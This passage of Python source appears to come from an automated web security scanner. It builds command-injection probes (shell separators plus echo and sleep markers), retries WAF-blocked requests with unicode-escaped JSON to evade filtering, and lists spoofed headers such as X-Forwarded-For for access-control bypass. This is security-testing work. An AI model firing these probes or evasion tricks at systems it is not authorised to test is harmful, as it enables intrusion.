        "raw_rc_q": raw_rc_q, "raw_rc_b": raw_rc_b, "ordered_leaf": ordered_leaf, "path_names": path_names,
        "file_fields": set(contracts.sanitize_param_names(rc.get("file_fields") or ())),
        "q_cands": list(dict.fromkeys(focus + list(obs_q) + wm_params + q_names + raw_rc_q + path_names + need)),
        "b_cands": list(dict.fromkeys(focus + list(obs_b) + wm_params + ordered_leaf + raw_rc_b + need)),
    }

def _write_payload_with_siblings(task, param, value, *, structured_fallback_flat=True, sibling_value="parallax_probe", json_mode=True, include_file_placeholders=True):
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    if json_mode and param:
        structured, _ = _structured_write_payload(rc, param, value)
        if structured is not None:
            return structured
    if not structured_fallback_flat:
        return {param: value} if param else {}
    form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    body_params = contracts.sanitize_param_names(rc.get("body_params") or ()) or (contracts.sanitize_param_names(list(form_defaults.keys())) if form_defaults else [])
    payload = {
        other: contracts.typed_default_value(other, param_types=param_types, form_defaults=form_defaults, as_json=bool(json_mode), fallback=sibling_value)
        for other in body_params if other != param and other not in file_fields
    }
    if include_file_placeholders:
        for fld in [f for f in file_fields if f != param][:4]:
            payload.setdefault(fld, sibling_value)
    if param:
        payload[param] = value
    return payload

_AUTH_REDIRECT_PATH_RE = re.compile(r"(?:^|/)(?:login|signin|sign-in|log-in|sso|oauth|auth/login|session/new)(?:/|$|\?)", re.I)
_DESTRUCTIVE_ACTION_PATH_RE = re.compile(r"(?:^|/)(?:delete|remove|revoke|logout|signout|destroy|drop|purge|deactivate|disable|reset|restore)(?:/|$)", re.I)
_GENERIC_TEXT_BODY_FIELDS = ("text", "content", "comment", "message", "body", "title")

def _write_accept_3xx_enabled() -> bool:
    return os.environ.get("FX_WRITE_ACCEPT_3XX", "1").strip() != "0"

def _is_write_accepted_response(resp, endpoint: str) -> bool:
    st = getattr(resp, "status_code", None) if resp is not None else None
    if not isinstance(st, int) or isinstance(st, bool):
        return False
    if 200 <= st < 300:
        return True
    if not _write_accept_3xx_enabled() or st not in (301, 302, 303, 307, 308):
        return False
    ep_str = str(endpoint or "").strip()
    ep_origin = contracts.url_origin(ep_str)
    headers = getattr(resp, "headers", None)
    if not ep_origin or not hasattr(headers, "items"):
        return False
    loc = next((v for k, v in headers.items() if isinstance(k, str) and k.lower() == "location"), None)
    if not isinstance(loc, str) or not (loc_clean := loc.strip()):
        return False
    if "\\" in loc_clean or any(ord(c) < 32 or ord(c) == 127 for c in loc_clean) or contracts.has_ambiguous_url_syntax(loc_clean):
        return False
    try:
        resolved = urllib.parse.urljoin(ep_str, loc_clean)
    except ValueError:
        return False
    if contracts.has_ambiguous_url_syntax(resolved) or contracts.url_origin(resolved) != ep_origin:
        return False
    target_path = contracts.url_path(resolved)
    try:
        unquoted = urllib.parse.unquote(target_path)
    except Exception:                                             # noqa: BLE001
        unquoted = target_path
    return not (_AUTH_REDIRECT_PATH_RE.search(unquoted) or _DESTRUCTIVE_ACTION_PATH_RE.search(unquoted))

def _candidate_stored_write_fields(task: dict, b_cands: list[str], *, max_fields: int = 4) -> list[str]:
    limit = max(1, int(max_fields or 4))
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    if contract_body := contracts.sanitize_param_names(rc.get("body_params") or ()):
        focus = contracts.sanitize_param_names(t.get("focus_params") or ())
        return ([f for f in focus if f in contract_body] + [f for f in contract_body if f not in focus])[:limit]
    return (contracts.sanitize_param_names(b_cands + list(_GENERIC_TEXT_BODY_FIELDS)) or list(_GENERIC_TEXT_BODY_FIELDS))[:limit]

def feedback_bypass_enabled() -> bool:
    return os.environ.get("FX_FEEDBACK_BYPASS", "1").strip() != "0"

def _unicode_escape_json_str(val: str) -> str:
    return '"' + "".join(f"\\u{ord(ch):04x}" if ord(ch) <= 0xFFFF else json.dumps(ch, ensure_ascii=True)[1:-1] for ch in str(val)) + '"'

def encode_json_unicode_values(obj) -> str:
    if isinstance(obj, dict):
        return "{" + ", ".join(f"{json.dumps(str(k), ensure_ascii=False)}: {encode_json_unicode_values(v)}" for k, v in obj.items()) + "}"
    if isinstance(obj, (list, tuple)):
        return "[" + ", ".join(encode_json_unicode_values(x) for x in obj) + "]"
    if isinstance(obj, str):
        return _unicode_escape_json_str(obj)
    if obj is None or isinstance(obj, (bool, int)):
        return json.dumps(obj)
    if isinstance(obj, float):
        return json.dumps(obj) if math.isfinite(obj) else "null"
    return _unicode_escape_json_str(str(obj))

def _is_waf_block_403(resp) -> bool:
    if resp is None or getattr(resp, "status_code", None) != 403:
        return False
    sig = _rate_breaker.classify_defense_signal(403, headers=getattr(resp, "headers", None), body=(getattr(resp, "text", "") or "")[:8192])
    return bool(sig.get("blocked") and sig.get("kind") == "waf_block")

def _try_waf_json_unicode_send(req_fn, method, url, payload, resp, *, extra_headers=None):
    if not (feedback_bypass_enabled() and _rate_breaker.unified_rate_guard_enabled() and _is_waf_block_403(resp)):
        return None, ""
    surv_guard = _rate_breaker.current_run_guard()
    if surv_guard is not None and not surv_guard.waf_observed(url):
        surv_guard.record_response(url, 403, getattr(resp, "headers", None), (getattr(resp, "text", "") or "")[:8192])
    if surv_guard is not None and not surv_guard.waf_observed(url):
        return None, ""
    kw, u_body, _ = _encode_carrier_kwargs("json_unicode", payload)
    u_hdrs = {**dict(extra_headers or {}), **(kw.get("headers") or {})} if not any(str(hk).lower() == "content-type" for hk in (extra_headers or {})) else dict(extra_headers)
    return req_fn(method, url, timeout=10, allow_redirects=False, data=kw["data"], headers=u_hdrs), u_body

def _should_negotiate_alt_carrier(resp) -> bool:
    st = getattr(resp, "status_code", None)
    if st in (400, 415, 422):
        return True
    if not feedback_bypass_enabled():
        return False
    return True if st == 406 else (bool(_rate_breaker.classify_defense_signal(st, headers=getattr(resp, "headers", None), body=(getattr(resp, "text", "") or "")[:8192]).get("blocked")) if st == 403 else False)

def _send_write_with_contract(req_fn, task, method, endpoint, payload, *, headers=None):
    last, extra_headers, unicode_retried = (None, "", ""), dict(headers or {}), False
    for idx, (enc, kwargs, audit_body) in enumerate(_write_request_variants(task, payload)):
        if idx > 0 and last[0] is not None and not _should_negotiate_alt_carrier(last[0]):
            break
        send_kw = {**kwargs, **({"headers": dict(extra_headers)} if extra_headers else {})}
        try:
            resp = req_fn(method, endpoint, timeout=10, allow_redirects=False, **send_kw)
        except Exception:                                         # noqa: BLE001
            return last if last[0] is not None else (None, "", "")
        if resp is None:
            return last
        last = (resp, enc, audit_body)
        if _is_write_accepted_response(resp, endpoint):
            return last
        if enc == "json" and not unicode_retried:
            try:
                u_resp, u_body = _try_waf_json_unicode_send(req_fn, method, endpoint, payload, resp, extra_headers=extra_headers)
            except Exception:                                     # noqa: BLE001
                return last
            if u_resp is not None:
                unicode_retried = True
                last = (u_resp, "json_unicode", u_body)
                if _is_write_accepted_response(u_resp, endpoint):
                    return last
    return last

def send_contract_param_probe(req_fn, audit_fn, rundir, task, *, method: str, endpoint: str, param: str, value: str, source: str, phase: str, payload_fn=None, first_enc_fn=None, json_err_fn=None, wm_feedback_fn=None):
    req_method = str(method or "GET").upper()
    rc_task = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    req_body = None
    t0 = time.monotonic()
    if req_method in ("GET", "HEAD", "OPTIONS"):
        url = mutate_get_or_path_url(endpoint, rc_task, param, value, req_method, keep_fragment=False)
        req_args = {"method": req_method, "url": url, "data": {param: value}}
        try:
            resp = req_fn(req_method, url, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
    else:
        url = endpoint
        payload = payload_fn(task, param, value) if callable(payload_fn) else _write_payload_with_siblings(task, param, value)
        structured_payload = contracts.structured_mutation_enabled() and contracts.build_structured_write_payload(rc_task, param, value)[0] is not None
        is_list_payload = isinstance(payload, list)
        ct_task = str(rc_task.get("content_type") or "").lower()
        is_mp = bool(not is_list_payload and ("multipart/form-data" in ct_task or (not ct_task and (rc_task.get("has_file_input") is True or rc_task.get("file_fields")))))
        mp_files = _multipart_files_for_contract(rc_task) if is_mp else {}
        first_enc = "multipart" if is_mp else ("json" if (structured_payload or is_list_payload) else (first_enc_fn(task) if callable(first_enc_fn) else "form"))
        req_args = {"method": req_method, "url": url}

        def _send_enc(enc: str):
            nonlocal req_body, req_args
            kw, req_body, arg_tail = _encode_carrier_kwargs(enc, payload, mp_files)
            req_args = {"method": req_method, "url": url, **arg_tail}
            return req_fn(req_method, url, timeout=10, allow_redirects=False, **kw)

        def _try_unicode(cur_resp):
            nonlocal t0, req_body, req_args
            u_resp, u_body = _try_waf_json_unicode_send(req_fn, req_method, url, payload, cur_resp)
            if u_resp is not None:
                t0, req_body = time.monotonic(), u_body
                req_args = {"method": req_method, "url": url, "data": u_body, "headers": {"Content-Type": "application/json"}}
                if callable(wm_feedback_fn) and getattr(u_resp, "status_code", 500) < 400:
                    wm_feedback_fn("carrier_fallback:json_unicode")
            return u_resp

        try:
            resp = _send_enc(first_enc)
            if resp is None:
                return None
            st = getattr(resp, "status_code", None)
            waf_sig = _rate_breaker.classify_defense_signal(st, headers=getattr(resp, "headers", None), body=(getattr(resp, "text", None) or "")[:8192]) if (st in (403, 406) and feedback_bypass_enabled()) else {"blocked": False}
            if first_enc == "json":
                if (u_resp := _try_unicode(resp)) is not None:
                    resp, st = u_resp, getattr(u_resp, "status_code", 500)
                allow_form = not is_list_payload and isinstance(payload, dict) and not (structured_payload and ("json" in ct_task or isinstance(rc_task.get("graphql_op"), dict)))
                if allow_form and isinstance(st, int) and st >= 400 and ((st == 415 if structured_payload else st in (400, 415, 422)) or (feedback_bypass_enabled() and st == 406)):
                    t0 = time.monotonic()
                    if (alt_resp := _send_enc("form")) is not None:
                        resp = alt_resp
                        if callable(wm_feedback_fn) and getattr(alt_resp, "status_code", 500) < 400:
                            wm_feedback_fn("carrier_fallback:form")
            elif (callable(json_err_fn) and json_err_fn(resp)) or (feedback_bypass_enabled() and (st == 406 or waf_sig.get("blocked"))):
                t0 = time.monotonic()
                if (alt_resp := _send_enc("json")) is not None:
                    resp, alt_st = alt_resp, getattr(alt_resp, "status_code", 500)
                    if callable(wm_feedback_fn) and alt_st < 400:
                        wm_feedback_fn("carrier_fallback:json")
                    elif alt_st == 403 and (u_resp := _try_unicode(alt_resp)) is not None:
                        resp = u_resp
            if waf_sig.get("blocked") and callable(wm_feedback_fn):
                wm_feedback_fn(f"defense:{waf_sig.get('rule') or 'waf_block'}")
        except Exception:                                         # noqa: BLE001
            return None
    if resp is None:
        return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)
    body, status = getattr(resp, "text", None) or "", getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    ctype = _lower_headers(getattr(resp, "headers", None)).get("content-type", "")
    ref, ln, lp = audit_fn(rundir, method=req_method, url=url, request_body=req_body, status=status, body=body, identity=actor_id, source=source, extra={"phase": phase, "param": param})
    return {
        "resp": resp, "status": status, "body": body, "content_type": ctype, "url": url, "method": req_method,
        "param": param, "value": value, "req_body": req_body, "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args, "actor_id": actor_id, "elapsed_ms": elapsed_ms, "ref": ref or "", "line": ln, "log_path": lp or "",
    }

def _action_readback_excluded(task, endpoint):
    if not (base := str(endpoint or "").split("?", 1)[0].rstrip("/")):
        return False
    try:
        explicit, _ = contracts.resolve_explicit_readback_urls(task if isinstance(task, dict) else {}, endpoint)
    except Exception:                                             # noqa: BLE001
        explicit = []
    return not any(isinstance(u, str) and u.split("?", 1)[0].rstrip("/") == base for u in (explicit or ()))

def _prune_action_readback(cands, task, endpoint, *, always=False, keep_urls=None):
    items = [u for u in (cands or ()) if isinstance(u, str) and u and not _DESTRUCTIVE_ACTION_PATH_RE.search(urllib.parse.unquote(contracts.url_path(u)))]
    base = str(endpoint or "").split("?", 1)[0].rstrip("/")
    safe = [u for u in items if u.split("?", 1)[0].rstrip("/") != base]
    if always:
        return safe
    return items if (not safe or not _action_readback_excluded(task, endpoint)) else [u for u in items if u in safe or u in (keep_urls or ())]

def _read_readback_pages(req_fn, audit_fn, rundir, urls, source, *, limit=5):
    out = {}
    if isinstance(urls, (list, tuple)):
        for url in urls[:limit]:
            if isinstance(url, str) and url and url not in out:
                body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, source)
                out[url] = {"url": url, "body": body or "", "status": st, "ref": ref or "", "content_type": ct or ""}
    return out

def _pick_write_readback(task, endpoint, runtime, pre_pages, write_resp, marker, *, req_fn, audit_fn, rundir, source, exclude_urls=None, prune_action=False):
    pre_pages = pre_pages if isinstance(pre_pages, dict) else {}
    cands = discover_readback_candidates(task, endpoint, write_resp=write_resp, runtime=runtime)
    if prune_action:
        resp_ptrs = extract_response_readback_urls(tools.normalize_url(endpoint or ""), status=getattr(write_resp, "status_code", None), headers=dict(getattr(write_resp, "headers", None) or {}), body=getattr(write_resp, "text", None) or "") if write_resp is not None else []
        cands = _prune_action_readback(cands, task, endpoint, keep_urls=resp_ptrs)
    excluded = {str(u).split("?", 1)[0].rstrip("/") for u in (exclude_urls or ()) if isinstance(u, str) and u}
    best, best_rank = None, -1
    for idx, url in enumerate(cands[:6]):
        if str(url).split("?", 1)[0].rstrip("/") in excluded:
            continue
        if prune_action and getattr(write_resp, "status_code", None) in (301, 302, 303, 307, 308):
            if not (isinstance(bst := pre_pages.get(url, {}).get("status"), int) and 200 <= bst < 300):
                continue
        if not marker and (url not in pre_pages or (pre_pages.get(url) or {}).get("status") is None):
            continue
        pre = pre_pages.get(url) or {"url": url, "body": "", "status": None, "ref": "", "content_type": ""}
        body, st, ref, ct = _read_snapshot_text(req_fn, audit_fn, rundir, url, source)
        if not (isinstance(st, int) and 200 <= st < 300):
            continue
        diff = evidence_assert.assess_write_readback_diff(pre.get("body") or "", body or "", marker, before_status=pre.get("status"), after_status=st, content_type=ct)
        if not diff.get("changed"):
            continue
        ct_low = str(ct or "").lower()
        rank = 20 + max(0, 6 - idx) + (40 if diff.get("marker_added") else 0) + (3 if "json" not in ct_low else 0) + (1 if st == 200 else 0)
        if rank > best_rank:
            best_rank = rank
            best = {"url": url, "before": pre.get("body") or "", "before_status": pre.get("status"), "after": body or "", "after_status": st, "after_ref": ref or "", "content_type": ct or "", "diff": diff}
        if diff.get("marker_added") and "json" not in ct_low:
            break
    return best

_HASH_ROUTE_KEYS = ("q", "query", "search", "keyword", "term", "text", "msg", "message", "tab", "view", "page", "section", "mode", "name", "id", "url", "redirect", "next", "target", "lang")
_INLINE_SCRIPT_BLOCK_RE = re.compile(r"<script\b[^>]*>([\s\S]{1,32768}?)</script>", re.I)
_HASH_API_SIGNAL_RE = re.compile(r"\b(?:location\.(?:hash|search)|URLSearchParams|hashchange)\b|\.\s*hash\b")
_HASH_KEY_PATTERNS = (
    re.compile(r"""\.get\(\s*['"]([A-Za-z_][A-Za-z0-9_\-]{0,31})['"]\s*\)"""),
    re.compile(r"""(?:[\?&^]|\\b|\(\?:[\^&|]+\))([A-Za-z_][A-Za-z0-9_\-]{0,31})\s*="""),
    re.compile(r"""['"]#?(?:[\?&])?([A-Za-z_][A-Za-z0-9_\-]{0,31})=['"]"""),
)

def _extract_inline_hash_keys(html_text):
    if not isinstance(html_text, str) or "<script" not in html_text.lower():
        return []
    found = []
    for m in _INLINE_SCRIPT_BLOCK_RE.finditer(html_text):
        if _HASH_API_SIGNAL_RE.search(blk := (m.group(1) or "")):
            for rx in _HASH_KEY_PATTERNS:
                for km in rx.finditer(blk):
                    if (key := str(km.group(1) or "").strip()) and key not in found and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_\-]{0,31}", key):
                        found.append(key)
    return found[:8]

def _fragment_url_variants(url, payload, task=None, *, limit=18, extra_keys=None):
    if not isinstance(url, str) or not url:
        return []
    try:
        parts = urllib.parse.urlsplit(url)
    except ValueError:
        return []
    base = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, ""))
    if not (payload_s := str(payload or "")):
        return [base]
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    raw_keys = [str(raw or "").strip() for src in (extra_keys, t.get("focus_params"), rc.get("query_params"), rc.get("body_params")) for raw in contracts.sanitize_param_names(src or ())]
    keys = list(dict.fromkeys([k for k in raw_keys if k and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_\-]{0,31}", k)] + list(_HASH_ROUTE_KEYS)))
    quoted = urllib.parse.quote(payload_s, safe="")
    return list(dict.fromkeys([base + "#" + quoted] + [f"{base}#{k}={quoted}" for k in keys[:max(1, limit - 1)]]))

def _browser_url_variants(url, payload, task=None, *, limit=18, extra_keys=None):
    if not (variants := _fragment_url_variants(url, payload, task, limit=limit, extra_keys=extra_keys)):
        return []
    frag_ordered = variants[1:] + variants[:1]
    if not (payload_s := str(payload or "")) or os.environ.get("FX_MODERN_WEB_PRIMITIVES", "1").strip() == "0":
        return frag_ordered
    t = task if isinstance(task, dict) else {}
    rc = t.get("request_contract") if isinstance(t.get("request_contract"), dict) else {}
    if not (q_keys := list(dict.fromkeys(k for src in (t.get("focus_params"), rc.get("query_params")) for k in contracts.sanitize_param_names(src or ())))):
        return frag_ordered
    try:
        sp = urllib.parse.urlsplit(url)
        base_q = dict(urllib.parse.parse_qsl(sp.query, keep_blank_values=True))
    except ValueError:
        return frag_ordered
    q_variants = [urllib.parse.urlunsplit((sp.scheme, sp.netloc, sp.path, urllib.parse.urlencode({**base_q, qk: payload_s}, doseq=True), "")) for qk in q_keys[:2]]
    return list(dict.fromkeys(q_variants + frag_ordered))[:max(4, limit + len(q_variants))]

_CMDI_PARAM_HINTS = ("cmd", "command", "exec", "execute", "ping", "host", "hostname", "ip", "target", "domain", "url", "addr", "address", "query", "q", "name")

def _cmdi_param_candidates(task, q_cands, b_cands, method):
    t = task if isinstance(task, dict) else {}
    pool = list(contracts.sanitize_param_names(t.get("focus_params") or ())) + list(contracts.sanitize_param_names((q_cands if method == "GET" else b_cands) or ())) + list(contracts.sanitize_param_names(t.get("need_params") or ()))
    scored = sorted(
        (0 if (hit := next((i for i, h in enumerate(_CMDI_PARAM_HINTS) if h == raw.lower() or h in raw.lower()), None)) is not None else 1, hit if hit is not None else 99, idx, raw)
        for idx, raw in enumerate(dict.fromkeys(str(x) for x in pool if str(x).strip()))
    )
    return [x[3] for x in scored]

def _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint, param, value, *, source, phase):
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(task.get("request_contract"), dict) else {}
    if method in ("GET", "HEAD", "DELETE"):
        url, send_kw, audit_body, body = mutate_get_or_path_url(endpoint, rc, param, value, method, keep_fragment=True), {}, None, None
        audit_body = url
    else:
        url = (_mutated_path_url(endpoint, rc, param, value) if _param_is_path_target(endpoint, rc, param, method) else None) or endpoint
        structured, _ = _structured_write_payload(rc, param, value)
        ct = str(rc.get("content_type") or "").lower()
        is_mp = ("multipart" in ct) or (not ct and (rc.get("has_file_input") is True or rc.get("file_fields")))
        if structured is not None:
            body = structured
            send_kw, audit_body, _ = _first_write_send_kwargs(task, body, prefer_json=True)
        elif is_mp:
            body = _write_payload_with_siblings(task, param, value)
            send_kw, audit_body, _ = _first_write_send_kwargs(task, body, prefer_json=False)
        else:
            body = {param: value}
            obs_enc = str((task.get("_obs_encoding") if isinstance(task, dict) else "") or "").lower()
            enc_name = "form" if (("x-www-form-urlencoded" in ct) or (not ct and obs_enc == "form")) else "json"
            send_kw, audit_body, _ = _encode_carrier_kwargs(enc_name, body)
    t0 = time.monotonic()
    try:
        resp = req_fn(method, url, timeout=10, allow_redirects=False, **send_kw)
        if method not in ("GET", "HEAD", "DELETE") and body is not None and not str(rc.get("content_type") or "").strip() and getattr(resp, "status_code", None) in (400, 415, 422):
            alt_kw, alt_audit, _ = _encode_carrier_kwargs("json" if "data" in send_kw else "form", body)
            t0 = time.monotonic()
            alt_resp = req_fn(method, url, timeout=10, allow_redirects=False, **alt_kw)
            if alt_resp is not None and (200 <= int(getattr(alt_resp, "status_code", 0) or 0) < 300 or getattr(alt_resp, "status_code", None) not in (400, 415, 422)):
                resp, audit_body = alt_resp, alt_audit
    except Exception as exc:                                      # noqa: BLE001
        return {"status": None, "body": "", "elapsed_ms": None, "url": url, "param": param, "value": value, "ref": "", "line": None, "log_path": "", "error": type(exc).__name__}
    elapsed_ms = (time.monotonic() - t0) * 1000.0
    try:
        ref, ln, lp = audit_fn(rundir, method=method, url=url, request_body=audit_body, status=resp.status_code, body=resp.text or "", identity=getattr(resp, "identity_used", None), source=source, extra={"phase": phase, "param": param})
    except Exception:                                             # noqa: BLE001
        ref, ln, lp = "", None, ""
    return {"status": resp.status_code, "body": resp.text or "", "elapsed_ms": elapsed_ms, "url": url, "param": param, "value": value, "ref": ref, "line": ln, "log_path": lp, "content_type": _lower_headers(getattr(resp, "headers", None)).get("content-type", "")}

def _run_cmdi_differential(task, runtime, q_cands, b_cands, *, attempts_out=None):
    endpoint, method = str(task.get("endpoint") or ""), str(task.get("method") or "GET").upper()
    rundir, req_fn, audit_fn = runtime.get("rundir"), runtime["request_fn"], runtime["audit_fn"]
    mk_att, attach_att = runtime["harness_attempt_fn"], runtime["attach_audit_fn"]
    if not (params := _cmdi_param_candidates(task, q_cands, b_cands, method)):
        return None
    param, prefix = params[0], "127.0.0.1"
    a, b = 11 + (uuid.uuid4().int % 89), 101 + (uuid.uuid4().int % 899)
    marker = f"wparallax{a * b}" if f"parallax{a * b}" in prefix else f"parallax{a * b}"
    actor_id = (runtime.get("task_auth") or {}).get("identity_id") or "anonymous"

    def _rec_fail(entry):
        if attempts_out is not None and entry.get("status"):
            att = mk_att(task, method, entry["url"], None, entry["status"], entry["body"], False, "命令注入主动差分未成立（baseline）", source="cmdi_differential")
            attach_att(att, ev_ref=entry.get("ref") or "", ev_refs=([entry["ref"]] if entry.get("ref") else None), log_path=entry.get("log_path") or "", audit_line=entry.get("line"))
            attempts_out.append(_project_assert_fields(att))

    baseline = _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint, param, prefix, source="cmdi_differential", phase="baseline")
    if not (isinstance(baseline.get("status"), int) and 200 <= baseline["status"] < 300):
        _rec_fail(baseline)
        return None
    found, matched_sep = None, ""
    for sep in (";", "&&", "|", "\n"):
        payload = f"{prefix}{sep} echo parallax$(({a}*{b}))"
        inj = _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint, param, payload, source="cmdi_differential", phase="injected")
        if isinstance(inj.get("status"), int) and 200 <= inj["status"] < 300 and marker in str(inj.get("body") or "") and marker not in str(baseline.get("body") or ""):
            ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, runtime=runtime, differential={"marker": marker, "raw_input": f"{inj.get('url') or ''} {payload}", "baseline": {"status": baseline.get("status"), "body": baseline.get("body")}, "injected": {"status": inj.get("status"), "body": inj.get("body")}, "control": {"status": baseline.get("status"), "body": baseline.get("body")}})
            verdict = _pin_task_resource(evidence_assert.assess_evidence("cmdi", inj.get("body") or "", json.dumps({"url": inj["url"]}), inj["status"], json.dumps({"content_type": inj.get("content_type") or ""}), context=ctx), endpoint)
            if verdict.get("passed"):
                found, matched_sep = (inj, verdict, marker, None), sep
                break
    if found is None and os.environ.get("FX_CMDI_TIME_DIFF", "1") != "0":
        delay_ms = 2000
        tp = _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint, param, f"{prefix}; sleep {delay_ms // 1000}", source="cmdi_differential", phase="time_injected")
        tc = _send_param_observation(req_fn, audit_fn, rundir, task, method, endpoint, param, prefix, source="cmdi_differential", phase="time_control")
        if isinstance(tp.get("status"), int) and 200 <= tp["status"] < 300 and isinstance(tc.get("status"), int) and 200 <= tc["status"] < 300 and isinstance(tp.get("elapsed_ms"), (int, float)):
            ctx = _build_ctx(task, actor_id=actor_id, req_method=method, req_url=endpoint, runtime=runtime, differential={"delay_ms": delay_ms, "baseline": {"status": baseline.get("status"), "body": baseline.get("body"), "elapsed_ms": baseline.get("elapsed_ms")}, "injected": {"status": tp.get("status"), "body": tp.get("body"), "elapsed_ms": tp.get("elapsed_ms")}, "control": {"status": tc.get("status"), "body": tc.get("body"), "elapsed_ms": tc.get("elapsed_ms")}})
            verdict = _pin_task_resource(evidence_assert.assess_evidence("cmdi", tp.get("body") or "", json.dumps({"url": tp["url"]}), tp["status"], "", context=ctx), endpoint)
            if verdict.get("passed"):
                found, matched_sep = (tp, verdict, f"sleep-{delay_ms}ms", tc), ";"
    if found is None:
        _rec_fail(baseline)
        return None
    injected, verdict, proof, ctrl_entry = found
    reason = str(verdict.get("reason") or "")
    baseline_ref = baseline.get("ref") or audit_fn(rundir, method=method, url=baseline.get("url") or endpoint, status=baseline.get("status"), body=baseline.get("body") or "", source="cmdi_differential", extra={"phase": "baseline_final"})[0]
    refs = list(dict.fromkeys(r for r in (baseline_ref, injected.get("ref"), (ctrl_entry or {}).get("ref")) if r))
    atts = []
    for ent, ok, why in ((baseline, False, "命令注入基线对照（未注入受控命令）"), (injected, True, reason)):
        att = mk_att(task, method, ent.get("url") or endpoint, None, ent.get("status"), ent.get("body") or "", ok, why, source="cmdi_differential")
        if ok:
            att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=ent.get("ref") or (baseline_ref if ent is baseline else ""), ev_refs=refs, log_path=ent.get("log_path") or "", audit_line=ent.get("line"))
        atts.append(att)
    return _commit_confirmed_finding(
        task, atts, attempts_out, attack="cmdi", endpoint=endpoint, method=method,
        title=f"命令注入：{endpoint} 的 {param} 参数可执行受控命令（{reason[:80]}）",
        model_evidence=json.dumps({"baseline": (baseline.get("body") or "")[:240], "injected": (injected.get("body") or "")[:240], "proof": proof}, ensure_ascii=False),
        request={"method": method, "url": injected.get("url") or endpoint, "body": None},
        response_short=(injected.get("body") or ""), evidence_ref=injected.get("ref") or baseline_ref, evidence_refs=refs,
        source="harness:param_differential:cmdi", reason=reason, verdict=verdict,
        extra_fields={"cmdi_differential": {"param": param, "proof": proof, "sep": matched_sep, "baseline_url": baseline.get("url"), "injected_url": injected.get("url")}},
    )

_SINGLE_BYPASS_HEADER_PROBES = (("X-Forwarded-For", "127.0.0.1"), ("X-Real-IP", "127.0.0.1"), ("X-Forwarded-Host", "localhost"), ("X-Original-URL", "{path}"), ("X-Rewrite-URL", "{path}"), ("X-HTTP-Method-Override", "GET"))

def _single_bypass_header_variants(endpoint):
    path = contracts.url_path(endpoint) or "/"
    return [(name, path if raw_val == "{path}" else raw_val) for name, raw_val in _SINGLE_BYPASS_HEADER_PROBES]

def _infer_readback_url(task, endpoint):
    if explicit_urls := contracts.resolve_explicit_readback_urls(task, endpoint)[0]:
        return tools.normalize_url(explicit_urls[0])
    parts = urllib.parse.urlsplit(tools.normalize_url(endpoint or ""))
    path = parts.path.rstrip("/")
    if "/" in path.lstrip("/") and (parent := path.rsplit("/", 1)[0]) and parent != path:
        return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parent, "", ""))
    return None

def _state_title(task, reason, status, after_body, identity):
    parsed = _safe_json_loads(after_body)
    owner = next((v.strip() for k in ("owner", "owner_id", "user_id", "created_by", "account") if isinstance(parsed, dict) and isinstance(v := parsed.get(k), str) and v.strip()), None)
    ep = task.get("endpoint")
    if owner and identity and owner == identity:
        return f"{ep}：{identity} 既是记录属主又能自执行动作（{reason}）"[:220]
    return (f"{ep}：{identity or '?'} 改动了属主为 {owner} 的记录（{reason}）" if owner else f"{ep}：动作返回 {status} 后触发状态/不变量异常（{reason}）")[:220]

# 原语 1：多身份 / 匿名 / 伪造或旧令牌对照重放
_LOW_PRIV_ROLE_ENUMS = frozenset({"user", "guest", "anonymous", "member", "free", "basic", "default", "standard", "normal", "regular", "viewer", "reader", "public"})
_L0_OWNERSHIP_CACHE: dict[str, tuple[object, ownership.OwnershipIndex]] = {}
_L0_OWNERSHIP_CACHE_LOCK = threading.Lock()

@contextlib.contextmanager
def _switched_identity(task_auth, sessions, target_id=None, *, patch_sessions=True, restore_id=None, check_restore_in_sessions=False, patch_identity_id=False):
    prev_ident = tools.identity_snapshot()[1]
    has_ta = isinstance(task_auth, dict)
    orig_sessions, orig_iid = (task_auth.get("sessions"), task_auth.get("identity_id")) if has_ta else (None, None)
    try:
        if patch_sessions and has_ta:
            task_auth["sessions"] = dict(sessions) if check_restore_in_sessions else sessions
        if patch_identity_id and has_ta and target_id:
            task_auth["identity_id"] = target_id
        if target_id and target_id != "anonymous":
            tools.set_identity(target_id, sessions=sessions)
        yield
    finally:
        if patch_identity_id and has_ta:
            task_auth["identity_id"] = orig_iid
        if patch_sessions and has_ta:
            task_auth["sessions"] = orig_sessions
        try:
            if patch_identity_id:
                tools.set_identity(orig_iid or "anonymous", sessions=(orig_sessions if isinstance(orig_sessions, dict) else {"anonymous": {}}))
            elif check_restore_in_sessions:
                r_target = restore_id if (restore_id and isinstance(sessions, dict) and restore_id in sessions) else (prev_ident if (prev_ident and isinstance(sessions, dict) and prev_ident in sessions) else "anonymous")
                tools.set_identity(r_target, sessions=(sessions if r_target != "anonymous" else None))
            elif prev_ident:
                tools.set_identity(prev_ident, sessions=(orig_sessions if isinstance(orig_sessions, dict) else (sessions if isinstance(sessions, dict) else None)))
            else:
                tools.set_identity("anonymous")
        except Exception:                                         # noqa: BLE001
            pass

def _call_as_actor(req_fn, actor_id, sessions, method, url, **kw):
    tools.set_identity(actor_id, sessions=sessions)
    try:
